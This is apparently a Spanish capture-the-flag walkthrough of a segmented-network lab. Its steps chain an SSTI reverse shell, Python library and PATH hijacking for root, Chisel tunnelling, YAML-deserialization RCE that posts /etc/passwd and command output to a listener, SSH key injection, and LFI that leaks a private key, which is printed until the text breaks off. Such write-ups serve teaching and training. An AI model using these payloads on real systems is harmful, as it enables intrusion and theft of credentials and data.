**Dificultad:** Difícil (★★★★★☆☆☆)

**Categoría:** IoT Firmware Analysis / Command Injection / Privilege Escalation

**Autor:** SBZTNGNR

**Fecha**: 08-12-2026

**Plataforma**: WhoAmI-Labs.com

---
![01](images/01.png)

---
<h1 align="center">Descripción</h1>
Arquitectura de red corporativa segmentada. Compromete el host accesible en el perímetro inicial y utiliza técnicas de reenvío de tráfico y túneles para alcanzar activos aislados en la red interna.

---
<h1 align="center">Reconocimiento</h1>
## 1.1 Escaneo NMap:
```bash
nmap -sV -sC -p- --min-rate 5000 172.25.1.10 -oN scan_shadow_pivot.txt
```

**Resultados:**

```bash
Starting Nmap 7.991 ( https://nmap.org ) at 2026-12-06 19:46 -0300
Nmap scan report for 172.25.1.10
Host is up (0.000021s latency).
Not shown: 65528 closed tcp ports (reset)
PORT     STATE SERVICE VERSION
21/tcp   open  ftp     vsftpd 3.0.5
22/tcp   open  ssh     OpenSSH 8.9p1 Ubuntu 3ubuntu0.18 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   256 49:a5:08:4b:90:6a:9b:b4:79:a5:99:20:64:b3:45:6e (ECDSA)
|_  256 7c:13:a4:54:2b:69:4d:ec:ab:19:66:65:8e:5b:1c:1d (ED25519)
25/tcp   open  smtp    Postfix smtpd
|_smtp-commands: Ok
80/tcp   open  http    Werkzeug httpd 3.1.9 (Python 3.10.12)
|_http-server-header: Werkzeug/3.1.9 Python/3.10.12
|_http-title: NetPulse Systems v2.4 | Perimeter Gateway
110/tcp  open  pop3    Dovecot pop3d
|_pop3-capabilities: ERROR: Script execution failed (use -d to debug)
3306/tcp open  mysql   MySQL 8.0.35
| mysql-info: 
|   Protocol: 10
|   Version: 8.0.35
|   Thread ID: 13
|   Capabilities flags: 65535
|   Some Capabilities: DontAllowDatabaseTableColumn, LongColumnFlag, FoundRows, Support41Auth, SupportsTransactions, InteractiveClient, Speaks41ProtocolNew, Speaks41ProtocolOld, SwitchToSSLAfterHandshake, IgnoreSigpipes, IgnoreSpaceBeforeParenthesis, SupportsLoadDataLocal, ODBCClient, SupportsCompression, ConnectWithDatabase, LongPassword, SupportsMultipleResults, SupportsMultipleStatments, SupportsAuthPlugins
|   Status: Autocommit
|   Salt: \x1F~+!O98\x12\x1D\x07&L4\3M-6%1
|_  Auth Plugin Name: mysql_native_password
8088/tcp open  http    MiniServ 2.000 (Webmin httpd)
| http-auth: 
| HTTP/1.0 401 Unauthorized\x0D
|_  Basic realm=NetPulse Remote Console
|_http-title: Site doesn't have a title (text/html).
|_http-server-header: MiniServ/2.000
MAC Address: 3E:86:3B:61:E6:08 (Unknown)
Service Info: Host:  edge.netpulse.local; OSs: Unix, Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 11.09 seconds
```
*Puertos Abiertos: 21, 22, 25, 80, 3306, 8088*

## 1.2 Enumeración Web (Puerto 80)

**Con GoBuster:**
```bash
gobuster dir -u http://172.25.1.10/ -w /usr/share/wordlists/dirb/common.txt -x html,txt,php,json 
```

**Resultados:**
```bash
===============================================================
Gobuster v3.8.2
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
===============================================================
[+] Url:                     http://172.25.1.10/
[+] Method:                  GET
[+] Threads:                 10
[+] Wordlist:                /usr/share/wordlists/dirb/common.txt
[+] Negative Status codes:   404
[+] User Agent:              gobuster/3.8.2
[+] Extensions:              php,json,html,txt
[+] Timeout:                 10s
===============================================================
Starting gobuster in directory enumeration mode
===============================================================
Progress: 23065 / 23065 (100.00%)
===============================================================
Finished
===============================================================
```

De momento no se han encontrado resultados, pero la página web en el puerto 80 nos da una muy valiosa pista:
## 1.3 Inspección Web:


![02](images/02.png)

Al realizar una prueba con:
```bash
curl -i -X http://172.25.1.10/api/reports/generator
```

Este nos devuelvo un json:

```bash
HTTP/1.1 400 BAD REQUEST
Server: Werkzeug/3.1.9 Python/3.10.12
Date: Sun, 06 Dec 2026 22:57:12 GMT
Content-Type: application/json
Content-Length: 44
Connection: close

{"error":"Missing template_name parameter"}
```

Intentamos interactuar con este enviandole:

```bash
curl -i -X POST http://172.25.1.10/api/reports/generator \
-H "Content-Type: application/json" \
-d '{"template_name":"reporte"}'
```

Lo que nos devuelve:
```bash
HTTP/1.1 200 OK
Server: Werkzeug/3.1.9 Python/3.10.12
Date: Sun, 06 Dec 2026 23:02:04 GMT
Content-Type: application/json
Content-Length: 37
Connection: close

{"rendered":"reporte","status":"ok"}
```

Ahora que obtuvimos una respuesta positiva, intentamos comprobar posible **SSTI**


> [!NOTE] Qué es SSTI:
> **SSTI** significa ==**inyección de plantillas del lado del servidor**== (_Server-Side Template Injection_), una vulnerabilidad de seguridad web que ocurre cuando una aplicación inserta datos enviados por el usuario directamente dentro de una plantilla que el servidor procesa y evalúa como código

Utilizamos una expresión matemática  para saber si el servidor evalúa expresiones dentro del servidor o simplemente nos devuelve la expresión literal enviada por nosotros:

```bash
curl -i -X POST http://172.25.1.10/api/reports/generator \
  -H "Content-Type: application/json" \
  -d '{"template_name":"{{7*7}}"}'
```

Efectivamente, nos devuelve **49 en vez de la expresion que hemos enviado**, por lo tanto estamos ante un **Server-Side Template Injection (SSTI)** y aunque la cabecera nos devuelva Werkzerg como servidor, debemos identificar el motor de plantillas que utiliza (Dado que Werkzeug pertenece al entorno Python, Jinja2 podría ser un candidato como motor de plantillas):

![03](images/03.png)

Para obtener más información del motor de plantillas, enviamos el parametro **{{config}}** como valor de **template_name**

```bash
curl -s -X POST http://172.25.1.10/api/reports/generator \
  -H "Content-Type: application/json" \
  -d '{"template_name":"{{config}}"}'
```

![04](images/04.png)

La respuesta nos mostró un objeto con parametros propios de Flask. Lo que refuerza nuestra hipótesis de la utilización de Jinja2. Ahora vamos a comprobar si podemos acceder a los atributos internos de un objeto desde la plantilla.

```bash
curl -s -X POST http://172.25.1.10/api/reports/generator \
  -H "Content-Type: application/json" \
  -d '{"template_name":"{{config.__class__}}"}'
```

**Respuesta**:
```bash
{"message":"Security policy violation","status":"error"}
```

Al intentar acceder al atributo __class__ del objeto config, la aplicación respondió con Security policy violation. Esto evidencia la presencia de un mecanismo de filtrado que restringe determinadas expresiones de plantilla. Por lo tanto, intentaremos probar **{{cycler}}**, que es un objeto habitual en Jinja2 para identificar el motor de plantillas:

```bash
 curl -s -X POST http://172.25.1.10/api/reports/generator \
  -H "Content-Type: application/json" \
  -d '{"template_name":"{{cycler}}"}'
```

**Respuesta**
```json
{"rendered":"&lt;class &#39;jinja2.utils.Cycler&#39;&gt;","status":"ok"}
```
La respuesta confirma la utilización de **Jinja2**

---
<h1 align="center">1.2. Explotación (Edge)</h1>

Primero que nada, ponemos a la escucha nuestra máquina Kali:

```bash
nc -lvnp 4444
```

Utilizamos la siguiente secuencia:
```bash
curl -s -X POST http://172.25.1.10/api/reports/generator \
  -H "Content-Type: application/json" \
  -d '{"template_name": "{{ self.__init__.__globals__.__builtins__.__import__(\"os\").popen(\"bash -c \\\"bash -i >& /dev/tcp/IP_ATACANTE/4444 0>&1\\\"\").read() }}"}'
```

![05](images/05.png)
# Explicación del comando:

 - Realizamos la petición web normal, que hemos estado haciendo todo este rato, más el encabezado HTTP:

```http
curl -s -X POST http://172.25.1.10/api/reports/generator \
  -H "Content-Type: application/json" \
```
*-s es el mdo silecioso*

- Ahora realizamos la petición que intentamos que se procesé en el sistema, la expresión Jinja2, Python:
```bash
-d '{"template_name": "{{ self.__init__.__globals__.__builtins__.__import__(\"os\").popen(\"bash -c \\\"bash -i >& /dev/tcp/IP_ATACANTE/4444 0>&1\\\"\").read() }}"}'
{"rendered":"","status":"ok"}
```

| Elemento           | Función                                                 |
| ------------------ | ------------------------------------------------------- |
| `self`             | Objeto disponible en el contexto de la plantilla        |
| `__init__`         | Accede al inicializador del objeto                      |
| `__globals__`      | Accede al espacio global de variables de la función     |
| `__builtins__`     | Accede a las funciones y objetos incorporados de Python |
| `__import__("os")` | Importa el módulo `os`                                  |
| `os.popen()`       | Ejecuta un comando y abre un flujo para leer su salida. |
| `.read()`          | Intenta leer esa salida, osea, bash -c....              |

---
<h1 align="center">[Estabilizar Shell]</h1>
**En Edge:**
```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

**CTRL+Z**:
```bash
stty raw -echo; fg
```

**DOBLE ENTER:**
```bash
export TERM=xterm-256color; export SHELL=bash; stty rows 44 cols 180
```

---
<h1 align="center">1.3. Escalada de Privilegios (Edge)</h1>
Al ejecutar **sudo -l**, encontramos que el usuario `webops` podía ejecutar **/opt/netpulse/cleanup.py** como cualquier usuario, sin contraseña.

```bash
Matching Defaults entries for webops on edge:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin, use_pty

User webops may run the following commands on edge:
    (ALL) NOPASSWD: /usr/bin/python3 /opt/netpulse/cleanup.py
```

Al inspeccionar el script:

```python
#cleanup.py
import os
import glob
import logger

for f in glob.glob("/tmp/*.log"):
    try:
        os.remove(f)
    except:
        pass

logger.log("Routine cleanup verified")
```

y descubrimos que importa un módulo local llamado **logger.py:**
```python
def log(msg):
    pass
```
*Sin acciones*

Para conseguir elevar privilegios vamos a usar el **logger.py**, para aprovechar import en el código de **cleanup.py** (sin tocar el script principar, ambos modificables por **webops**), mediante la técnica de **Python Library Hijacking**, ejecutamos el siguiente comando para modificar **logger.py**:

```bash
echo -e 'import os\nos.system("/bin/bash -p")' > logger.py
```

y luego solo:

```bash
sudo -u root /usr/bin/python3 /opt/netpulse/cleanup.py
```

Y conseguimos el **root** en **Edge**:
![06](images/06.png)

```bash
root@edge:~# cat root.txt 
PivotLabs{edge_r00t_pyth0n_h1j4ck_pr1v}
```

---
<h1 align="center">2. Pivot</h1>

Para el siguiente salto es opcional tener **Chisel** en la máquina **Edge/Pivot/Vault** :
(Solo en caso de querer usar tus herramientas desde Kali)
# Paso 1: Abrir un Servidor HTTP en Kali:
```python
# (Desde /usr/local/bin/ o donde tengan el binario)
python3 -m http.server 8000
```

# Paso 2: Pasarlo a Edge y Darle Permisos
```bash
# (Desde Edge, sin necesidad de instalar nada)
curl -O http://IP_Kali:8000/chisel
# (Darle persmisos de usuario)
chmod +x chisel
```

# Paso 3: Ejecución de Cliente y Servidor Chisel:
```bash
# (En Kali, servidor)
chisel server -p 8080 --socks5 --reverse

# (En Edge, cliente)
./chisel client IP_KALI:8080 R:socks 
```
*Previa configuración de proxychains*

---
<h1 align="center">2.1. Descubrimiento de Hosts</h1>

ahora, necesitamos acceso a Pivot y para ello, necesitamos saber las interfaces, mediante **hostname -I** o el archivo **/etc/hosts**. Luego descubrir cual es el siguiente salto, para ello utilizamos el siguiente comando:

```bash
for x in $(seq 254); do ping -c1 -W1 172.25.2.${x} & done | grep from
```

**Resultado:**

```bash
64 bytes from 172.25.2.10: icmp_seq=1 ttl=64 time=0.059 ms
64 bytes from 172.25.2.20: icmp_seq=1 ttl=64 time=0.076 ms
```

Del escaneo contra la red `172.25.2.0/24` obtenemos dos respuestas: `172.25.2.10` y `172.25.2.20`. La primera, `172.25.2.10`, corresponde a nuestra propia interfaz `eth1` (confirmado previamente con `hostname -I`), por lo que no es un host nuevo sino la propia máquina `edge` respondiéndose a sí misma. El verdadero hallazgo es `172.25.2.20`, una IP que no aparecía en nuestra lista de interfaces ni en `/etc/hosts`: se trata de un host distinto, alcanzable desde `edge`, y por tanto nuestro siguiente objetivo (pivot).

```
# IP propias conocidas: 172.25.1.10 (eth0), 172.25.2.10 (eth1)
# Del resultado del barrido, descartamos 172.25.2.10 (somos nosotros)
# Host nuevo descubierto: 172.25.2.20 -> siguiente objetivo
```

<h1 align="center">2.3 Descubrimiento de Puertos vía Edge</h1>
Para descubrir puertos mediante la máquina Edge a la siguiente, utilizamos el siguiente comando:

```bash
for port in {1..10000}; do (echo > /dev/tcp/172.25.2.20/$port) >/dev/null 2>&1 && echo "Puerto abierto: $port"; done
```

El cual nos dió como resultado:

```bash
Puerto abierto: 22
Puerto abierto: 6379
Puerto abierto: 8000
Puerto abierto: 9200
```

| Puerto | Servicio                             |
| ------ | ------------------------------------ |
| 22     | SSH (Posible entrada)                |
| 6379   | Redis (Repuestas Genéricas)          |
| 8000   | HTTP (De los más prometedores)       |
| 9200   | Elasticsearch (Respuestas Genéricas) |
Dadas las pruebas a los puertos 6379 y 9200, las cuales daban respuestas genéricas con respecto a su servicio, nos enfocamos en el puerto 8000 HTTP.

Lo primero que nos dio al realizar un curl fué:

```http
HTTP/1.1 200 OK
Server: Werkzeug/3.1.9 Python/3.10.12
Date: Tue, 08 Dec 2026 02:46:21 GMT
Content-Type: application/json
Content-Length: 129
Connection: close

{"endpoints":["/api/v1/health","/api/v1/sync/task"],"service":"CorpSec Gateway API","status":"ready","version":"1.8.4-internal"}

```

Dos Endpoints los cuales nos dieron esto:
```bash
curl -i http://172.25.2.20:8000//api/v1/health
```
```http
HTTP/1.1 200 OK
Server: Werkzeug/3.1.9 Python/3.10.12
Date: Tue, 08 Dec 2026 02:47:31 GMT
Content-Type: application/json
Content-Length: 35
Connection: close
```

Y:
```bash
curl -i http://172.25.2.20:8000//api/v1/sync/task
```
```
HTTP/1.1 405 METHOD NOT ALLOWED
Server: Werkzeug/3.1.9 Python/3.10.12
Date: Tue, 08 Dec 2026 02:47:14 GMT
Content-Type: text/html; charset=utf-8
Allow: POST, OPTIONS
Content-Length: 153
Connection: close
```

este último al aplicar el metodo POST, nos respondió:

```JSON
{"code":401,"status":"unauthorized"}
```

Por lo cual se necesitaba un tipo de autenticación, al investigar un poco en Edge, el fichero **cluster.json** contenía lo siguiente: 

```JSON
{
  "node_id": "EDGE-01",
  "environment": "Production-DMZ",
  "internal_gateway": "172.25.2.20:8000",
  "sync_api_token": "SecOps_Cluster_Auth_Token_9841!"
}
```

y aunque se tenia el valor del token, la cabecera era desconocida, por tanto se realizo un fuzzing con cabeceras personalizadas:

```bash
HEADERS=(
  
  X-Cluster-Auth
  X-Access-Token
  X-Internal-Token
  X-Cluster-Auth-Token
  X-Sync-Token
  X-Cluster-Key
  X-Gateway-Token
  X-Cluster-Secret
  X-Cluster-API-Key
  X-Node-Token
  X-Cluster-Token
  Cluster-Token
  Cluster-Auth-Token
  X-Service-Token
  X-Auth-Token
  X-API-Key
  X-Api-Key
  Authorization
  Auth-Token
  Token
)

echo "== Probando /api/v1/sync/task =="
for h in "${HEADERS[@]}"; do
  code=$(curl -s -o /dev/null -w "%{http_code}" -X POST \
    http://172.25.2.20:8000/api/v1/sync/task \
    -H "$h: SecOps_Cluster_Auth_Token_9841!" \
    -H 'Content-Type: application/json' \
    --data-binary 'task: test')
  echo "$h -> $code"
done
```

**Resultados**:
```bash
X-Cluster-Auth -> 401
X-Access-Token -> 401
X-Internal-Token -> 401
X-Cluster-Auth-Token -> 401
X-Sync-Token -> 401
X-Cluster-Key -> 401
X-Gateway-Token -> 401
X-Cluster-Secret -> 401
X-Cluster-API-Key -> 401
X-Node-Token -> 401
X-Cluster-Token -> 200
Cluster-Token -> 401
Cluster-Auth-Token -> 401
X-Service-Token -> 401
X-Auth-Token -> 401
X-API-Key -> 401
X-Api-Key -> 401
Authorization -> 401
Auth-Token -> 401
Token -> 401

```

La válida era **X-Cluster-Token**, teniendo esto en cuenta se realizó la petición de prueba:

```bash
curl -i -X POST 'http://172.25.2.20:8000/api/v1/sync/task' \
  -H 'X-Cluster-Token: SecOps_Cluster_Auth_Token_9841!' \
  -H 'Content-Type: application/json' \
  --data-binary 'task: test'
```

**Respuesta:**

```bash
HTTP/1.1 200 OK
Server: Werkzeug/3.1.9 Python/3.10.12
Date: Tue, 08 Dec 2026 03:15:37 GMT
Content-Type: application/json
Content-Length: 60
Connection: close

{"payload_type":"<class 'dict'>","status":"task_processed"}

```

Luego de una serie de pruebas, de determino que el servidor procesa el cuerpo de la petición como YAML, aun cuando la cabecera Content-Type indicaba application/json. Dado que JSON es sintácticamente compatible con YAML, el envío inicial (task: test) fue interpretado correctamente como un diccionario, lo cual no permitía aún determinar si el parser era seguro. Para confirmarlo, se envió la cabecera Content-Type: application/yaml junto con el payload **!!python/object/apply:builtins.complex [1, 2]**, una etiqueta propia de PyYAML que solo es procesada por yaml.load() sin un Loader restringido (a diferencia de yaml.safe_load(), que la rechaza). El servidor respondió con payload_type: <class 'complex'>, confirmando que el objeto fue instanciado y ejecutado en el backend. Esto evidencia una vulnerabilidad de deserialización insegura de YAML (equivalente a CWE-502), que permite invocar cualquier función importable de Python, incluyendo funciones del sistema operativo, abriendo la puerta a ejecución remota de código.

```bash
curl -i -X POST 'http://172.25.2.20:8000/api/v1/sync/task' \
  -H 'X-Cluster-Token: SecOps_Cluster_Auth_Token_9841!' \
  -H 'Content-Type: application/json' \
  --data-binary '!!python/object/apply:builtins.complex [1, 2]'
```

**Respusta:**

```bash
HTTP/1.1 200 OK
Server: Werkzeug/3.1.9 Python/3.10.12
Date: Tue, 08 Dec 2026 14:59:18 GMT
Content-Type: application/json
Content-Length: 63
Connection: close

{"payload_type":"<class 'complex'>","status":"task_processed"}
```

Tras confirmar la ejecución de comandos, nos encontramos con el problema de que la respuesta era simplemente el tipo de dato que devolvía, no el que esperabamos (**stdout**) y su estado, esto debido a que **os.system** solo devuelve el código del proceso, no el texto imprimible en pantalla.
Para resolver esto, necesitábamos un canal alternativo de salida (out-of-band), independiente de la respuesta HTTP de la API. Dado que la topología de red permitía que Pivot (**172.25.2.20**) iniciara conexiones hacia Edge (**172.25.2.10**), decidimos aprovechar esa conectividad: levantamos un servidor HTTP simple en Edge, y modificamos el comando ejecutado en Pivot para que, en lugar de solo correr y descartar su salida, enviara el resultado directamente a ese servidor mediante una petición POST. Para esto creamos un **receptor** en Edge que reciba toda esta información en Python:

```python
cat > /tmp/recv.py <<'PY'
from http.server import HTTPServer, BaseHTTPRequestHandler

class Receiver(BaseHTTPRequestHandler):
    def do_POST(self):
        length = int(self.headers.get('Content-Length', 0))
        data = self.rfile.read(length)

        with open('/tmp/pivot', 'wb') as f:
            f.write(data)

        self.send_response(200)
        self.end_headers()
        self.wfile.write(b'OK')

HTTPServer(('0.0.0.0', 8888), Receiver).serve_forever()
PY
```

Lo iniciamos en segundo plano:

``` bash
nohup python3 /tmp/recv.py >/tmp/recv.log 2>&1 &
```

El receptor:

1.  Escucha en todas las interfaces de Edge, en el puerto *8888*.
2.  Acepta solicitudes HTTP POST.
3.  Lee el cuerpo de la solicitud.
4.  Guarda los bytes recibidos en */tmp/pivot_passwd*.
5.  Responde *200 OK*.

*nohup* permite que el proceso continúe aunque se cierre la terminal;
*&* lo ejecuta en segundo plano.

----
<h1 align="center">2.4 Extracción de Datos desde Pivot</h1>

Para extraer datos utilizamos la siguiente secuencia:

```bash
curl -i -X POST http://172.25.2.20:8000/api/v1/sync/task \
  -H 'X-Cluster-Token: SecOps_Cluster_Auth_Token_9841!' \
  -H 'Content-Type: application/yaml' \
  --data-binary '!!python/object/apply:os.system ["curl -s -X POST --data-binary @/etc/passwd http://172.25.2.10:8888/"]'
```

![07](images/07.png)

Teniendo *secops* como único usuario, descargamos la información de su directorio:

```bash
curl -i -X POST http://172.25.2.20:8000/api/v1/sync/task \
  -H 'X-Cluster-Token: SecOps_Cluster_Auth_Token_9841!' \
  -H 'Content-Type: application/yaml' \
  --data-binary '!!python/object/apply:os.system ["curl -s -X POST --data-binary \"$(ls -la /home/secops)\" http://172.25.2.10:8888/"]'
```

*Resultado*

```bash
drwx------ 2 secops secops 4096 Dec 8 14:50 .  
drwxr-xr-x 1 root root 4096 Dec 8 14:50 ..  
-rw-r--r-- 1 secops secops 220 Jan 6 2022 .bash_logout  
-rw-r--r-- 1 secops secops 3771 Jan 6 2022 .bashrc  
-rw-r--r-- 1 secops secops 807 Jan 6 2022 .profile  
-rw------- 1 secops secops 39 Dec 8 14:50 user.txt
```

ya que no se tenían pistas de como ingresar, se dispuso a crear una entrada mediante *ssh*, creando una llave desde el mismo *Edge*:

<h1 align="center">2.5 Creación de Llave SSH Para el Usuario Secops</h1>
- Verificamos primero con que usuario estamos ejecutando comandos:
```bash
curl -i -X POST http://172.25.2.20:8000/api/v1/sync/task \
  -H 'X-Cluster-Token: SecOps_Cluster_Auth_Token_9841!' \
  -H 'Content-Type: application/yaml' \
  --data-binary '!!python/object/apply:os.system ["curl -s -X POST --data-binary \"$(id)\" http://172.25.2.10:8888/"]'
```

y efectivamente somos el usuario *secops*

- Creación de un par de claves:
```bash
  ssh-keygen -t ed25519 -f ./pivot_key -N ""
```
Esto crea *pivot_key* (privada) y *pivot_key.pub* (pública).

- Inyectamos la clave publica en *authorized_keys* mediante RCE:
```bash
curl -i -X POST http://172.25.2.20:8000/api/v1/sync/task \
  -H 'X-Cluster-Token: SecOps_Cluster_Auth_Token_9841!' \
  -H 'Content-Type: application/yaml' \
  --data-binary '!!python/object/apply:os.system ["mkdir -p /home/secops/.ssh && echo \"ssh-ed25519 AAAA... root@edge\" > /home/secops/.ssh/authorized_keys && chown -R secops:secops /home/secops/.ssh && chmod 700 /home/secops/.ssh && chmod 600 /home/secops/.ssh/authorized_keys"]'
```

- Conectamos:
```bash
ssh -i ./pivot_key secops@172.25.2.20 
```
![08](images/08.png)

----
<h1 align="center">2.6 Escalada de Privilegios en Pivot</h1>

Al ingresar a a *Pivot* y ejecutar *find / -perm -4000 -type f 2>/dev/null* nos devolvió:

```bash
/usr/local/bin/net_diag
/usr/lib/openssh/ssh-keysign
/usr/bin/chfn
/usr/bin/gpasswd
/usr/bin/su
/usr/bin/newgrp
/usr/bin/umount
/usr/bin/passwd
/usr/bin/chsh
/usr/bin/mount
/usr/bin/sudo

```

*net_diag* que al analizarlo con *strings* nos devolvió la siguiente ruta, digna de un *path hijacking*:

```Text
traceroute -m 3 127.0.0.1
```

sin ruta absoluta, por ende, esta fue la consecución de ordenes para obtener root:
```bash
cd /tmp
cat > traceroute <<'EOF'
#!/bin/bash
/bin/bash -p
EOF

chmod +x traceroute
export PATH=/tmp:$PATH

/usr/local/bin/net_diag
```

![09](images/09.png)![[Pasted image 20261208131150.png|436]]

Bandera Root en Pivot:
```Text
PivotLabs{pivot_r00t_p4th_h1j4ck_succ3ss}
```

----

<h1 align="center">3. Ingreso a Vault</h1>
Teniendo ya root en Pivote, nos faltaba el ultimo salto, para eso averiguamos nuestras interfaces en Pivote con *hostname -I*:

```bash
172.25.2.20 172.25.3.20 
```

teniendo ambas revisamos que host disponibles habían, tal como lo hicimos anteriormente:

```bash
for x in $(seq 254); do ping -c1 -W1 172.25.3.${x} & done | grep from
```

*Respuesta:*

```bash
64 bytes from 172.25.3.20: icmp_seq=1 ttl=64 time=0.045 ms
64 bytes from 172.25.3.30: icmp_seq=1 ttl=64 time=0.082 ms
```

Por ende, la siguiente es 172.25.3.30, repetimos y buscamos puertos abiertos:

```bash
for port in {1..10000}; do (echo > /dev/tcp/172.25.3.30/$port) >/dev/null 2>&1 && echo "Puerto abierto: $port"; done
```

*Respuesta:*

```bash
Puerto abierto: 22
Puerto abierto: 8081
Puerto abierto: 9090
```

# 3.1 Pruebas a Los Puertos 8081 y 9090

```bash
curl -i http://172.25.3.30:8081/
HTTP/1.1 200 OK
Content-Type: text/html
Content-Length: 104
Connection: close

<!DOCTYPE html><html><body><h3>Internal Docs</h3><p>Static repository: /var/www/dummy/</p></body></html>
```

Y el más prometedor:

```bash
curl -i http://172.25.3.30:9090/
```

*Resultado:*

```bash
HTTP/1.1 200 OK
Host: 172.25.3.30:9090
Date: Tue, 08 Dec 2026 18:06:02 GMT
Connection: close
X-Powered-By: PHP/8.1.2-1ubuntu2.28
Content-type: text/html; charset=UTF-8

<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <title>VaultKey Enterprise Core v1.1</title>
    <style>
        body { background: #0b0f19; color: #f8fafc; font-family: monospace; padding: 2.5rem; }
        .box { background: #121826; border: 1px solid #1e293b; border-radius: 8px; padding: 1.5rem; max-width: 700px; margin: 0 auto; }
        h1 { color: #f59e0b; }
        a { color: #38bdf8; text-decoration: none; }
        a:hover { text-decoration: underline; }
    </style>
</head>
<body>
    <div class="box">
        <h1>VaultKey Core Console v1.1</h1>
        <p>Encrypted Secrets Vault & Certificate Authority [SEGMENT CORE]</p>
        <hr style="border-color: #1e293b;">
        <p>Status: <span style="color: #10b981;">&#9679; Service Active</span></p>
        <p><a href="/view.php?page=status">Inspect Cluster Component Status</a></p>
    </div>
</body>
</html>
```

El parámetro *page=status* resultó sospechoso: nombrar directamente un recurso interno es un patrón típico de LFI cuando no hay validación adecuada. Entonces decidimos intentar:

```bash
curl -i http://172.25.3.30:9090/view.php?page=../../../../etc/passwd
```

*Resultado:*

```bash
HTTP/1.1 200 OK
Host: 172.25.3.30:9090
Date: Tue, 08 Dec 2026 18:09:46 GMT
Connection: close
X-Powered-By: PHP/8.1.2-1ubuntu2.28
Content-type: text/html; charset=UTF-8

root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/bin/sync
games:x:5:60:games:/usr/games:/usr/sbin/nologin
man:x:6:12:man:/var/cache/man:/usr/sbin/nologin
lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin
mail:x:8:8:mail:/var/mail:/usr/sbin/nologin
news:x:9:9:news:/var/spool/news:/usr/sbin/nologin
uucp:x:10:10:uucp:/var/spool/uucp:/usr/sbin/nologin
proxy:x:13:13:proxy:/bin:/usr/sbin/nologin
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
backup:x:34:34:backup:/var/backups:/usr/sbin/nologin
list:x:38:38:Mailing List Manager:/var/list:/usr/sbin/nologin
irc:x:39:39:ircd:/run/ircd:/usr/sbin/nologin
gnats:x:41:41:Gnats Bug-Reporting System (admin):/var/lib/gnats:/usr/sbin/nologin
nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin
_apt:x:100:65534::/nonexistent:/usr/sbin/nologin
sshd:x:101:65534::/run/sshd:/usr/sbin/nologin
vaultadmin:x:1000:1000::/home/vaultadmin:/bin/bash
```

Dandonos como resultado el usuario *vaultadmin*, se intentó revisar en caso de existir una llave ssh:

```bash
curl -s "http://172.25.3.30:9090/view.php?page=../../../../home/vaultadmin/.ssh/id_rsa"
```

Con el resultado de la clave privada del usuario:

```bash
-----BEGIN OPENSSH PRIVATE KEY-----
b3BlbnNzaC1rZXktdjEAAAAABG5vbmUAAAAEbm9uZQAAAAAAAAABAAABFwAAAAdzc2gtcn
NhAAAAAwEAAQAAAQEAx1b7kjwwSz0FdopN/O5RNL4SN/e9yramfJh+A+PHkpTpFySiNOps
nImhUb/EbKRmJVV17iFQFrUZq3TarPd7R6cypq9yADSnLFY8s195Uj0UBB2GQ7MsT56w3a
FSUwNkWP77Ihu3bjqCaegaJ0/KlwIaUAnBJ4ZqrFeUmNX4oiM6uJxJiC6hEACcu9cNUQhJ
yvDmu0T4OkQLtLM6Nz3EFwpnK8Kf5A82tXo+jrVtey+T8grEVPVdkvK2xY1AZgpeY1TTUG
suXy9uAKq1XmXl1owll1ABB7GddOcMAgm6hzFgNHrvENhWQyO0xhs9eYrW583d66SvVLbw
CK1+MwF3FwAAA9Bx1qYocdamKAAAAAdzc2gtcnNhAAABAQDHVvuSPDBLPQV2ik387lE0vh
I3973KtqZ8mH4D48eSlOkXJKI06myciaFRv8RspGYlVXXuIVAWtRmrdNqs93tHpzKmr3IA
NKcsVjyzX3lSPRQEHYZDsyxPnrDdoVJTA2RY/vsiG7duOoJp6BonT8qXAhpQCcEnhmqsV5
SY1fiiIzq4nEmILqEQAJy71w1RCEnK8Oa7RPg6RAu0szo3PcQXCmcrwp/kDza1ej6OtW17
L5PyCsRU9V2S8rbFjUBmCl5jVNNQay5fL24AqrVeZeXWjCWXUAEHsZ105wwCCbqHMWA0eu
8Q2FZDI7TGGz15itbnzd3rpK9UtvAIrX4zAXcXAAAAAwEAAQAAAQAXmZ25J3UUQ0o1SZSI
IHLuyp3/kE4hBNTbJXat4TbMjOK3wbeOij6HnefCdPC9aA1L2D1ZDwqbVZ+PZAtLtRUcW5
gskdLuYU11e1Q+bExBx0dqYVB3DWxulLwd0S6c82ba/n0fAacK3tR302ndQ54ZmL8iwLTk
iA5zDv9hxNtl3o5kwKx7e0aO+tX5k5hw3zxPT7X3IOfsSGFewna6GLUHsq4T9d/CR0Giu5
5Nej2hzJ8jISPfwtq7zp3J3ZAb/7bpDw1Rphj/kMNNXG+i8wEii4id75LY/m06O9c10XzW
AbbdaqcGuE7sB3bYo0bBnGtUmmF6C9us9L78kJfcE/wxAAAAgQDUG71i6gKLgnSix6aVup
6YvfnuoHHtovTDrPFXI712vUyvdECnD8JVisWje0rI/NZXwNHhnMISHyBJ9hGW7405949p
aEyx/6I6D7ugV0TbL0d8w3KA7kAwDfW+Q1pRhU8UBfUekWeYqXYHKInCWQYrtG+AlkC5ND
Eu/ABdL0ZlkQAAAIEA4fNFg9Jr8eSu4wVS2nFgLrmvsR0gtnYMjYtxclHWmrsKNHmbfEd9
sP+j5xVMncF3goaImvHRDkeeS4T4CejGu0f9HkuDtQKc6XBPWtYhoHvXMahW3G5Xs1/Gtd
j6vlU/R4JA4aTM7YwbTz0iWUjqNEH7NOf8372zqB81HY1RSW8AAACBAOHZuhv76eE2bNkT
m0LLV9NSDdya+nwgZE9fAnMM2XLKYAUTwCQq3u3OebGLZ/ujms30n0MgNMHktQFswAoxYk
